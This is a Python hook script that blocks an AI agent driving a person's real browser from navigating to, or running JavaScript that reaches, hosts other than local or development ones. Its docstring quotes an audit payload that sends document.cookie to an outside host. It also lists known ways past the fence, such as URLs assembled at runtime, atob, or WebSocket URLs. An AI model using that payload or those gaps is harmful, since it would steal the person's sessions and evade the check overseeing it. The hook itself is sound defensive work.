#!/usr/bin/env python3
"""PreToolUse hook (Claude in Chrome: navigate, browser_batch, javascript_tool): the agent drives the person's REAL
browser, with their open sessions (mail, bank, work). `.claude/settings.json` allows the browser tools without a prompt
so the exploratory pass of /epe-3-execute and /epe-5-apply can run, and this hook is the fence that makes that safe:
navigation only goes to local or development hosts.

Allowed: file:// (local files, e.g. the prototypes), localhost, 127.0.0.1, [::1], *.localhost, *.test, plus `harness.json → browser_hosts` (exact host, or
".example.com" for a domain and its subdomains, e.g. a staging host). "back"/"forward" pass. In browser_batch every
navigate item is checked. It blocks in BOTH profiles: an allowed tool plus a warning would be no gate at all.
browser_hosts is read through the session snapshot (_config.load with the session id): a host added to harness.json
mid-session waits for the next session (C-35, 2026-12-21).

javascript_tool (C-35, 2026-12-21): the adversarial audit ran `fetch("https://<anywhere>/?d=" + document.cookie)` and
`location = "https://<anywhere>"` through javascript_tool, which this hook did not see, so the navigate fence was one
tool call wide. Now the code of a javascript_tool call (alone, or each javascript_tool item of a browser_batch) is
BLOCKed when it holds an http(s) URL whose host the navigate rules would refuse, or assigns `location` / calls
`location.assign|replace` / `window.open` with a protocol-relative `//host` that they would refuse. Code that only reads
or drives the DOM, and requests to relative paths or allowed hosts, pass.
Known limits: it sees URLs typed into navigate and written literally in the code, not a link clicked on an allowed
page, a URL built from pieces at runtime ("ht" + "tps://…", atob, String.fromCharCode) nor ws:// / wss://. Exit 0 on
error (never breaks the flow), with a WARN «guard-browser crashed (…): this call was NOT checked» since C-35
(2026-12-21), so a crash no longer looks like an allowed call.
"""
import os
import re
import sys
from urllib.parse import urlsplit

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _config import load  # noqa: E402
from _harness import guarded, read, respond  # noqa: E402

LOCAL_HOSTS = ("localhost", "127.0.0.1", "::1")
LOCAL_SUFFIXES = (".localhost", ".test")
# an absolute http(s) URL written in the code: up to the first quote, space, backtick, angle bracket or backslash
JS_URL = re.compile(r"https?://[^\s\"'`<>\\]+", re.I)
# a navigation target given as a string literal: location = / location.href = / location.assign( / .replace( / window.open(
JS_NAV = re.compile(r"(?:\blocation(?:\.href)?\s*=(?!=)|\blocation\.(?:assign|replace)\s*\(|\bwindow\.open\s*\()"
                    r"\s*([\"'`])(.*?)\1", re.S)


def host_of(url):
    url = url.strip()
    if "://" not in url:
        url = "https://" + url
    return (urlsplit(url).hostname or "").lower().rstrip(".")


def allowed(url, extra):
    if url.strip().lower() in ("back", "forward"):
        return True
    if url.strip().lower().startswith("file:"):  # a local file, e.g. a prototype in product/prototipos/
        return True
    try:
        host = host_of(url)
    except ValueError:  # urlsplit refuses some malformed netlocs (an unclosed «[»): not a host we know is local
        return False
    if not host:
        return False
    if host in LOCAL_HOSTS or host.endswith(LOCAL_SUFFIXES):
        return True
    for entry in extra:
        entry = str(entry).lower().strip()
        if entry.startswith(".") and (host == entry[1:] or host.endswith(entry)):
            return True
        if host == entry:
            return True
    return False


def short(name):
    return str(name or "").rsplit("__", 1)[-1]


def urls(ev):
    """The navigate targets of the call (navigate, or every navigate item of a browser_batch)."""
    tool = short(ev["tool"])
    inp = ev["input"]
    if tool == "navigate":
        return [inp.get("url") or ""]
    if tool == "browser_batch":
        found = []
        for item in inp.get("actions") or []:
            if isinstance(item, dict) and short(item.get("name")) == "navigate":
                found.append((item.get("input") or {}).get("url") or "")
        return found
    return []


def scripts(ev):
    """The JavaScript of the call: a javascript_tool's text, or that of every javascript_tool item of a browser_batch."""
    tool = short(ev["tool"])
    inp = ev["input"]
    items = []
    if tool == "javascript_tool":
        items = [inp]
    elif tool == "browser_batch":
        items = [(it.get("input") or {}) for it in inp.get("actions") or []
                 if isinstance(it, dict) and short(it.get("name")) == "javascript_tool"]
    out = []
    for i in items:
        if isinstance(i, dict):
            out += [v for k, v in i.items() if k in ("text", "code", "script", "expression") and isinstance(v, str)]
    return out


def js_targets(code, extra):
    """The hosts outside the fence that `code` reaches: absolute http(s) URLs anywhere in it, and protocol-relative
    navigation targets (`location = "//host"`, `window.open("//host")`). `\\/` (JSON-escaped slashes) is read as `/`."""
    code = code.replace("\\/", "/")
    bad = [u for u in JS_URL.findall(code) if not allowed(u, extra)]
    for _, target in JS_NAV.findall(code):
        t = target.strip()
        if t.startswith("//") and not allowed("https:" + t, extra):
            bad.append(t)
    return list(dict.fromkeys(bad))


def main():
    ev = read()
    if not ev or "claude-in-chrome" not in ev["tool"]:
        return 0
    extra = load(ev["cwd"], ev["sid"]).get("browser_hosts") or []
    blocked = [u for u in urls(ev) if not allowed(u, extra)]
    if blocked:
        return respond(ev, "block", (
            f"BLOCKED (browser fence). Navigation outside local/dev hosts: {', '.join(blocked)}.\n"
            "The browser tools run without a prompt only for localhost, 127.0.0.1, [::1], *.localhost, *.test and "
            "`harness.json → browser_hosts`. If this host is a development environment of this project, ask the "
            "person you work with to add it to browser_hosts (it counts from the next session); anything else they "
            "open themselves."))
    reached = [u for code in scripts(ev) for u in js_targets(code, extra)]
    if reached:
        return respond(ev, "block", (
            f"BLOCKED (browser fence). javascript_tool code that reaches outside local/dev hosts: "
            f"{', '.join(list(dict.fromkeys(reached))[:5])}.\n"
            "Code run in the person's real browser carries their sessions and cookies: a request or a navigation to "
            "another host is the same as navigating there. Allowed: localhost, 127.0.0.1, [::1], *.localhost, *.test, "
            "`harness.json → browser_hosts` and relative paths. Read or drive the DOM instead; if this host is a "
            "development environment of this project, ask the person to add it to browser_hosts (it counts from the "
            "next session)."))
    return 0


if __name__ == "__main__":
    sys.exit(guarded(main, "guard-browser"))
